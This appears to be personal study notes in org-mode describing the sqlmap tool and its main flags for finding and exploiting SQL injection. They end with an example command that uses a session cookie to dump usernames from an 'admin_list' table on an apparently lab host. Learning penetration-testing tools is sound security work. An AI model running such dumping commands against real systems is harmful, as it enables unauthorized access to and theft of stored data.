  ~sqlmap~ is a tool not unlike nmap but used for testing webapps for
  sql injection vulnerabilities. Not only does it test for it, but it
  allows for injection.

  * ~-u~ will specify the url
    * Make sure that the url includes the GET vars that are injectable.
  * ~--cookie~ can be useful when there is authentication involved
  * ~--dbs~ will search the SQL server for databases
  * ~-D~ is used to specify a database to search
  * ~--tables~ is used to search the specified database for tables
  * ~-T~ is used to search a specified table
  * ~-C~ will specify a column to use
  * ~--dump~ will dump data within a certain column.

  An example is below:

  #+BEGIN_SRC
sqlmap -u "https://10.0.5.31/entrance_exam/?page=take_exam&id=3" --level=3 --cookie="PHPSESSID=qlufvs067flt3rm1nem4l1aer5" -T admin_list -C username --dump
  #+END_SRC
